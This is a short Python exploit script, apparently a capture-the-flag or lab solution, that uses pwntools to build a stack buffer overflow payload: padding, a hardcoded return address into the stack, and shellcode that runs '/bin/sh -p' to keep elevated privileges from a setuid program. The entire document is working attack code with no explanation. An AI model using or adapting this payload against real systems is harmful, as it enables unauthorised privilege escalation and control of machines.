import struct
import sys

from pwn import asm, context, shellcraft

context.arch = "amd64"
context.os = "linux"

BUF      = 0x7fffffffecb0
OFFSET   = 88
RET      = BUF + OFFSET + 8

shellcode = asm(shellcraft.execve("/bin/sh", ["/bin/sh", "-p"], 0))

payload  = b"A" * OFFSET
payload += struct.pack("<Q", RET)
payload += shellcode
payload += b"\n"

sys.stdout.buffer.write(payload)

